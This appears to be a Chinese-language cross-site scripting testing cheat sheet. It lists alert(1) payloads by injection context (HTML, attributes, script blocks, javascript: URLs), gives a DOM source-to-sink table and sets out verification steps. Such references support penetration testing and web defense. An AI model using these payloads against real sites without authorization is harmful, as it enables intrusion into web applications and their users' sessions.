# 上下文与载荷

## HTML 文本

```html
<svg onload=alert(1)>
<img src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
```

## 属性值

双引号内：

```html
"><svg onload=alert(1)>
```

单引号内：

```html
'><svg onload=alert(1)>
```

无引号：

```html
 onmouseover=alert(1) x=
```

`href` / `src`：

```html
javascript:alert(1)
data:text/html,<script>alert(1)</script>
```

## script 块内

单引号字符串：

```js
';alert(1);//
```

模板字符串：

```js
${alert(1)}
```

JSON 内（`</script>` 未过滤时）：

```html
</script><script>alert(1)</script>
```

## DOM 型

source → sink 对照：

| sink | 风险形态 |
| --- | --- |
| `innerHTML` / `outerHTML` | 直接 HTML 注入 |
| `document.write` | 同上 |
| `location` 赋值 | `javascript:` |
| `eval` / `setTimeout(string)` | 代码执行 |
| `jQuery.html()` / `.append()` | 富文本 |

source：`location.hash/search`、`postMessage`、`document.referrer`、`localStorage`。

## 验证细节

- 用唯一标记（`riftXSS1`）确认反射位置，再换成载荷
- 浏览器验证优先用无头浏览器截图或 `--dump-dom`，只看 curl 回显不算执行
- 存储型要跨会话验证：写 → 退出 → 换账号/无痕 → 打开
